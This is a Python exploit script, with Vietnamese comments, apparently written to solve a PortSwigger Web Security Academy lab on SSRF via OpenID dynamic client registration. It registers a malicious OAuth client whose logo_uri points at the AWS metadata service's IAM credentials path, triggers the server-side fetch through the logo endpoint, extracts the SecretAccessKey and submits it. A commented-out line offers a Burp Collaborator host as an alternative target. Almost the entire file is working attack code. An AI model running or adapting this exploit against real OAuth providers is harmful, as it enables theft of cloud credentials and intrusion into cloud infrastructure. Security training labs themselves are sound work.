# python oauth2_solution_6.py -t https://0aa600a004302568811a079900950047.web-security-academy.net/ -u wiener -p peter -b https://a1cldo0xvb5nsmp5ulj9jligr7xylo9d.oastify.com/ --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import urllib.parse
import sys
import time
import json
from urllib.parse import urlparse, parse_qs


class OAuth2Exploit:
    def __init__(self, target_url, username, password, burp_collaborator, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password
        self.burp_collaborator = burp_collaborator.rstrip('/')

        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
    
    def logout(self, follow_redirects=False):
        url = f"{self.url}/logout"
        
        respone_logout = self.session.get(url=url, follow_redirects=follow_redirects)
        return respone_logout

    def my_account(self, follow_redirects=False):
        my_account_url = f"{self.url}/my-account"
        response = self.session.get(url=my_account_url, follow_redirects=follow_redirects)
        return response

    def send_request_get(self, url, headers=None, follow_redirects=False):
        response = self.session.get(url=url, headers=headers, follow_redirects=follow_redirects)
        return response

    def send_request_post(self, url, data=None, headers=None, follow_redirects=False):
        response = self.session.post(url=url, data=data, headers=headers, follow_redirects=follow_redirects)
        return response


def main():
    parser = argparse.ArgumentParser(description="Lab: SSRF via OpenID dynamic client registration")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("-b", "--burp-collaborator", required=True, help="Attacker server URL (e.g. http://Burp Collaborator URL (e.g. xxx.oastify.com))")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit_bot = OAuth2Exploit(args.target, args.username, args.password, args.burp_collaborator, args.proxy)
    
    print("\n[*] Step 1: Login và lấy URL OAuth2 init")
    response_my_account = exploit_bot.my_account(follow_redirects=True)
    
    url_step_1 = re.findall(r"(?<=\<meta\shttp\-equiv\=refresh\scontent\=\'3\;url\=).*(?=\')", response_my_account.text)
    if not url_step_1:
        print(f"[!] Failed to get URL OAuth2 init!")
        sys.exit(1)
    print(f"[!] DEBUG URL step 1: {url_step_1[0]}")
    
    oauth_domain = re.findall(r"(?<=https:\/\/).*?(?=\/)", urllib.parse.unquote_plus(url_step_1[0]))
    oauth_url = f"https://{oauth_domain[0]}"
    print(f"[+] OAuth domain: {oauth_domain[0]}")
    print(f"[+] OAuth URL: {oauth_url}")
    parsed_url = urlparse(url_step_1[0])
    query_params = parse_qs(parsed_url.query)

    client_id = query_params.get('client_id', [None])[0]
    redirect_uri = query_params.get('redirect_uri', [None])[0]
    response_type = query_params.get('response_type', [None])[0]
    scope = query_params.get('scope', [None])[0]
    nonce = query_params.get('nonce', [None])[0]

    print(f"client_id: {client_id}")
    print(f"redirect_uri: {redirect_uri}")
    print(f"response_type: {response_type}")
    print(f"scope: {scope}")
    print(f"nonce: {nonce}")

    print("\n[*] Step 2: Lấy cấu hình OpenID để tìm registration_endpoint")
    config_url = f"{oauth_url}/.well-known/openid-configuration"
    response_config = exploit_bot.send_request_get(url=config_url, follow_redirects=True)
    print(f"[+] Config response: {response_config.text}")
    
    try:
        config = json.loads(response_config.text)
    except json.JSONDecodeError:
        print("[!] Failed to parse JSON config")
        sys.exit(1)
    
    registration_endpoint = config.get('registration_endpoint')
    if not registration_endpoint:
        print("[!] Cannot find registration_endpoint in config")
        sys.exit(1)
    print(f"[+] Registration endpoint: {registration_endpoint}")


    print("\n[*] Step 3: Đăng ký client độc hại với logo_uri trỏ đến metadata service")
    
    # Sử dụng Burp Collaborator hoặc exploit server làm logo_uri để test SSRF
    # Ở đây, ta dùng metadata service của AWS
    logo_uri = "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin/"
    
    # Hoặc dùng exploit server để test SSRF trước
    # logo_uri = f"{exploit_bot.burp_collaborator}"
    
    registration_data = {
        "redirect_uris": ["https://example.com"],
        "logo_uri": logo_uri
    }
    
    print(f"[+] Registering client with logo_uri: {logo_uri}")
    response_reg = exploit_bot.send_request_post(
        url=registration_endpoint,
        data=json.dumps(registration_data),
        headers={"Content-Type": "application/json"},
        follow_redirects=True
    )
    print(f"[+] Registration response: {response_reg.text}")
    
    try:
        reg_response_json = json.loads(response_reg.text)
    except json.JSONDecodeError:
        print("[!] Failed to parse registration response")
        sys.exit(1)
    
    new_client_id = reg_response_json.get('client_id')
    if not new_client_id:
        print("[!] Cannot find client_id in registration response")
        sys.exit(1)
    print(f"[+] New client_id: {new_client_id}")


    print("\n[*] Step 4: Kích hoạt SSRF bằng cách request logo của client")
    
    # Endpoint logo thường có dạng /client/{client_id}/logo
    logo_endpoint = f"{oauth_url}/client/{new_client_id}/logo"
    print(f"[+] Requesting logo from: {logo_endpoint}")
    
    response_logo = exploit_bot.send_request_get(url=logo_endpoint, follow_redirects=True)
    print(f"[+] Logo response status: {response_logo.status_code}")
    print(f"[+] Logo response text: {response_logo.text}")

    print("\n[*] Step 5: Trích xuất SecretAccessKey từ response")
    
    # Tìm SecretAccessKey trong response
    secret_match = re.search(r'"SecretAccessKey"\s*:\s*"([^"]+)"', response_logo.text)
    if secret_match:
        secret_key = secret_match.group(1)
        print(f"[+] SecretAccessKey: {secret_key}")
        
        # Submit SecretAccessKey
        print("\n[*] Step 6: Submit SecretAccessKey")
        submit_url = f"{exploit_bot.url}/submitSolution"
        submit_data = {"answer": secret_key}
        response_submit = exploit_bot.send_request_post(
            url=submit_url,
            data=submit_data,
            follow_redirects=True
        )
        print(f"[+] Submit response status: {response_submit.status_code}")
        if response_submit.status_code == 200 and '"correct":true' in response_submit.text:
            print("[+] Lab solved!")
        else:
            print("[-] Failed to solve lab. Check the response.")
    else:
        print("[-] Cannot find SecretAccessKey in response")
        # In toàn bộ response để debug
        print(f"[DEBUG] Full response: {response_logo.text}")

if __name__ == "__main__":
    main()